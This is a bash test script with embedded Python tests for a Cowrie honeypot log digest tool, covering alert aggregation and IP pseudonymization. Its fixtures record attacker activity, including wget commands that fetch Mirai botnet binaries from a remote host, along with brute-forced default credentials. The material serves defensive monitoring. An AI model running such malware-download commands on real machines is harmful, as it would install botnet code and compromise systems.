#!/usr/bin/env bash
# cowrie-digest self-test — runs the digest against a fixture log and
# verifies the aggregation. No network, no Cowrie required.
set -euo pipefail

SRC_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
FIXTURE="${SRC_DIR}/tests/fixtures/sample_cowrie.jsonl"
TMP_CFG="$(mktemp)"
trap 'rm -f "${TMP_CFG}"' EXIT

cat > "${TMP_CFG}" <<EOF
COWRIE_LOG=${FIXTURE}
DIGEST_HOURS=876000
STATE_DIR=$(mktemp -d)
SENSOR_NAME=test-sensor
EOF

echo "==> running digest against fixture..."
OUT="$("${SRC_DIR}/digest.py" --print --config "${TMP_CFG}")"
echo "${OUT}"
echo ""

fail=0
check() {
    if grep -qF "$1" <<<"${OUT}"; then
        echo "PASS: report contains '$1'"
    else
        echo "FAIL: report missing '$1'" >&2
        fail=1
    fi
}

check "Connections:      4"
check "Unique IPs:       3"
check "Failed logins:    5"
check "Successful logins: 2"
check "Commands run:     3"
check "Files downloaded: 1"
check "198.51.100.23"
check "root/123456"
check "wget http://185.220.101.4/bins/mirai.x86"
check "http://185.220.101.4/bins/mirai.x86"
check "IPs that got a shell"

echo ""
echo "==> testing alert aggregation..."
python3 - "${SRC_DIR}" <<'PYEOF'
import sys
sys.path.insert(0, sys.argv[1])
from digest import build_alert_summary

successes = [("198.51.100.23", "root", "123456")] * 7 + [
    ("203.0.113.7", "admin", "admin")] * 2
downloads = [("198.51.100.23", "http://185.220.101.4/bins/mirai.x86", "ab12cd")]
out = build_alert_summary(successes, downloads, "test-sensor")
print(out)
assert "Successful logins: 9" in out, "count wrong"
assert "7x  198.51.100.23 → root/123456" in out, "top cred wrong"
assert "Malware downloads: 1" in out
assert "mirai.x86" in out
assert "sha256: ab12cd" in out
print("PASS: alert aggregation works")
PYEOF

echo ""
echo "==> testing pseudonymization (#8)..."
KEY_DIR="$(mktemp -d)"
python3 - "${SRC_DIR}" "${KEY_DIR}" <<'PYEOF'
import re
import subprocess
import sys
from pathlib import Path

sys.path.insert(0, sys.argv[1])
from lib.pseudo import Pseudonymizer, ensure_key

src, keydir = sys.argv[1], Path(sys.argv[2])
fixture = Path(src) / "tests/fixtures/sample_cowrie.jsonl"

# --- unit: Pseudonymizer semantics ---
key = ensure_key(keydir / "pseudo.key")
assert (keydir / "pseudo.key").stat().st_mode & 0o777 == 0o600, "key perms"
p = Pseudonymizer(key)
a1, a2 = p.pseudo_ip("198.51.100.23"), p.pseudo_ip("198.51.100.23")
assert a1 == a2, "not deterministic"
assert re.fullmatch(r"ip-[0-9a-f]{12}", a1), f"bad format: {a1}"
assert p.pseudo_ip("203.0.113.7") != a1, "collision between different IPs"
masked = p.mask("hit from 198.51.100.23 via http://185.220.101.4/bins/x v999.1.1.1")
assert "198.51.100.23" not in masked and "185.220.101.4" not in masked
assert "999.1.1.1" in masked, "invalid IPv4 should pass through"
assert "ip-" in masked and "/bins/x" in masked
print("PASS: pseudonymizer unit semantics (deterministic, format, URLs, invalid-IP passthrough)")

# --- e2e: --print output must contain ZERO raw IPv4 when key is present ---
cfg = keydir / "config.env"
statedir = keydir / "state"
statedir.mkdir()
cfg.write_text(
    f"COWRIE_LOG={fixture}\nDIGEST_HOURS=876000\nSTATE_DIR={statedir}\n"
    f"SENSOR_NAME=test-sensor\nPSEUDO_ENABLED=true\n"
    f"PSEUDO_KEY_PATH={keydir / 'pseudo.key'}\n"
)
out1 = subprocess.run([sys.executable, str(Path(src) / "digest.py"), "--print",
                       "--config", str(cfg)], capture_output=True, text=True)
assert out1.returncode == 0, out1.stderr
raw_ips = re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", out1.stdout)
assert not raw_ips, f"raw IPv4 leaked into output: {raw_ips}"
assert "ip-" in out1.stdout, "no pseudonyms in output"
assert "Connections:      4" in out1.stdout, "aggregation broke under masking"
assert "IPs that got a shell" in out1.stdout

# determinism across runs
out2 = subprocess.run([sys.executable, str(Path(src) / "digest.py"), "--print",
                       "--config", str(cfg)], capture_output=True, text=True)
assert out2.returncode == 0
assert out1.stdout == out2.stdout, "pseudonyms not stable across runs"

# --print-raw still available for local debugging
out3 = subprocess.run([sys.executable, str(Path(src) / "digest.py"), "--print-raw",
                       "--config", str(cfg)], capture_output=True, text=True)
assert out3.returncode == 0 and "198.51.100.23" in out3.stdout, "--print-raw broken"

# different key -> different pseudonym
key2 = ensure_key(keydir / "other.key")
p2 = Pseudonymizer(key2)
assert p2.pseudo_ip("198.51.100.23") != a1, "pseudonym must depend on key"
print("PASS: e2e — zero raw IPs in output, stable pseudonyms, --print-raw escape hatch")
PYEOF

echo ""
echo "==> testing IPv6 pseudonymization (#15)..."
python3 - "${SRC_DIR}" "${KEY_DIR}" <<'PYEOF'
import json
import re
import subprocess
import sys
from pathlib import Path

sys.path.insert(0, sys.argv[1])
from lib.pseudo import Pseudonymizer, load_key

src, keydir = sys.argv[1], Path(sys.argv[2])
fixture = Path(src) / "tests/fixtures/sample_cowrie.jsonl"
p = Pseudonymizer(load_key(keydir / "pseudo.key"))

# --- unit: IPv6 semantics ---
p6a = p.pseudo_ip6("2001:db8::1")
assert re.fullmatch(r"ip6-[0-9a-f]{12}", p6a), f"bad format: {p6a}"
assert p.pseudo_ip6("2001:DB8:0:0:0:0:0:1") == p6a, "normalization broke"
assert p.pseudo_ip6("2001:db8::2") != p6a, "collision between different IPv6"

m1 = p.mask("hit from 2001:db8::1 at 11:44:06, std::vector, bare :: here")
assert "2001:db8::1" not in m1 and "ip6-" in m1, "bare IPv6 not masked"
assert "11:44:06" in m1, "timestamp mangled"
assert "std::vector" in m1, "C++ scope mangled"
assert "bare :: here" in m1, "punctuation '::' mangled"

m2 = p.mask("url http://[2001:db8::cafe]/bins/x done")
assert "2001:db8::cafe" not in m2, "bracketed IPv6 not masked"
assert "[ip6-" in m2 and "]/bins/x" in m2, "URL bracket syntax broken"

m3 = p.mask("mapped ::ffff:198.51.100.23 end")
assert "198.51.100.23" not in m3 and "::ffff" not in m3, "IPv4-mapped partial mask"
assert "ip6-" in m3, "IPv4-mapped not masked as IPv6"
assert p.pseudo_ip6("::ffff:198.51.100.23") == p.pseudo_ip6("::ffff:c633:6417"), \
    "IPv4-mapped forms must share one pseudonym"

m4 = p.mask("zone fe80::1%eth0 x")
assert "eth0" not in m4 and "ip6-" in m4, "zone id leaked or address not masked"

print("PASS: IPv6 unit semantics (format, normalization, brackets, mapped, zone, false-positive safety)")

# --- e2e: fixture with IPv6 attacker events -> zero raw IPv6 in --print ---
fixture6 = keydir / "cowrie6.jsonl"
extra = [
    {"session": "eee5", "protocol": "ssh", "src_ip": "2001:db8::dead",
     "src_port": 55000, "eventid": "cowrie.session.connect",
     "timestamp": "2026-11-15T05:00:00.000000Z"},
    {"session": "eee5", "protocol": "ssh", "src_ip": "2001:db8::dead",
     "username": "root", "password": "qwerty",
     "eventid": "cowrie.login.success", "timestamp": "2026-11-15T05:00:01.000000Z"},
    {"session": "eee5", "protocol": "ssh", "src_ip": "2001:db8::dead",
     "input": "wget http://[2001:db8::cafe]/bins/mirai.arm7",
     "eventid": "cowrie.command.input", "timestamp": "2026-11-15T05:00:02.000000Z"},
]
fixture6.write_text(fixture.read_text() + "".join(json.dumps(e) + "\n" for e in extra))

cfg6 = keydir / "config6.env"
cfg6.write_text(
    f"COWRIE_LOG={fixture6}\nDIGEST_HOURS=876000\nSTATE_DIR={keydir / 'state'}\n"
    f"SENSOR_NAME=test-sensor\nPSEUDO_ENABLED=true\n"
    f"PSEUDO_KEY_PATH={keydir / 'pseudo.key'}\n"
)
out = subprocess.run([sys.executable, str(Path(src) / "digest.py"), "--print",
                      "--config", str(cfg6)], capture_output=True, text=True)
assert out.returncode == 0, out.stderr
assert "2001:db8" not in out.stdout, f"raw IPv6 leaked: {out.stdout}"
assert "ip6-" in out.stdout, "no IPv6 pseudonyms in output"
assert "Connections:      5" in out.stdout, "aggregation broke with IPv6 events"
assert "Successful logins: 3" in out.stdout, "login count broke with IPv6 events"
print("PASS: e2e — zero raw IPv6 in output, IPv6 pseudonyms present")
PYEOF

echo ""
if [[ ${fail} -eq 0 ]]; then
    echo "==> ALL TESTS PASSED"
else
    echo "==> TESTS FAILED" >&2
    exit 1
fi
